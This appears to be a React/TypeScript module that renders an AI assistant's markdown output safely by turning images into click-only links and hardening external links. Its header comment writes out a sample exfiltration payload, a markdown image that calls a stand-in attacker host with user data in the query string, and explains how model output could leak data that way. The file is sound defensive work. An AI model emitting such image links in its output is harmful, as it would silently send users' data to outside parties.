import type {Components} from "react-markdown";

/**
 * ak-551j (P1): markdown from the assistant (and the Wealth Digest narrative)
 * is model output, so it can carry `![x](https://attacker/?d=<data>)`. A
 * rendered <img> fires that GET the moment the message shows — no click —
 * which is a data-exfiltration path. Images are therefore NEVER rendered:
 * an image becomes a plain, non-fetching link the user can choose to open
 * (http/https only; anything else is just its alt text).
 *
 * Links open in a new tab with noopener/noreferrer/nofollow so following
 * one never leaks the app URL or replaces the app (and the chat stream).
 *
 * Raw HTML stays off (no rehype-raw anywhere), so an `<img>` tag in the
 * text renders as text and can't bypass this. react-markdown's default
 * urlTransform still strips `javascript:` and similar URLs.
 */

/** Only http(s) URLs may become a (click-only) link. */
export function safeHttpUrl(src: unknown): string | null {
    if (typeof src !== "string" || !src.trim()) return null;
    try {
        const u = new URL(src.trim());
        return u.protocol === "https:" || u.protocol === "http:" ? u.toString() : null;
    } catch {
        return null;
    }
}

/** Visible text for a blocked image. */
export function blockedImageLabel(alt: unknown): string {
    const a = typeof alt === "string" ? alt.trim() : "";
    return a ? `Image: ${a}` : "Image";
}

export const SAFE_LINK_REL = "noopener noreferrer nofollow";

/** Components map shared by every markdown surface that shows model output. */
export const SAFE_MARKDOWN_COMPONENTS: Components = {
    // Never render <img>: no request leaves the browser until the user clicks.
    img: ({src, alt}) => {
        const href = safeHttpUrl(src);
        const label = blockedImageLabel(alt);
        return href ? (
            <a href={href} target="_blank" rel={SAFE_LINK_REL} title="Image not loaded automatically. Open it in a new tab.">
                [{label}]
            </a>
        ) : (
            <span>[{label}]</span>
        );
    },
    a: ({href, children}) => (
        <a href={href} target="_blank" rel={SAFE_LINK_REL}>
            {children}
        </a>
    ),
};
